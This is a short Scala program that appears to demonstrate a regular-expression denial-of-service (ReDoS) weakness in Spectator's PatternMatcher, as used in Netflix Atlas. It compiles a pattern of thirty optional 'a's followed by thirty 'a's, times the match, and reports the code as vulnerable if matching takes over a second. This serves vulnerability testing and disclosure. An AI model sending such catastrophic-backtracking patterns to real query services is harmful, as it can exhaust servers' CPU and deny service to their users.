package com.netflix.atlas.core.model

import com.netflix.spectator.impl.PatternMatcher

object QueryRedosDemonstration {
  def main(args: Array[String]): Unit = {
    // 30 optional 'a's followed by 30 'a's. Matching against 30 'a's.
    // This triggers exponential backtracking in PatternMatcher.
    val regex = ("a?" * 30) + ("a" * 30)
    val input = "a" * 30
    println(s"Testing exponential regex with input of length ${input.length}...")

    val matcher = PatternMatcher.compile(s"^$regex")
    val start = System.currentTimeMillis()
    val result = matcher.matches(input)
    val duration = System.currentTimeMillis() - start

    println(s"Result: $result")
    println(s"Duration: $duration ms")

    if (duration > 1000) {
      println("VULNERABLE TO REDOS")
    }
  }
}
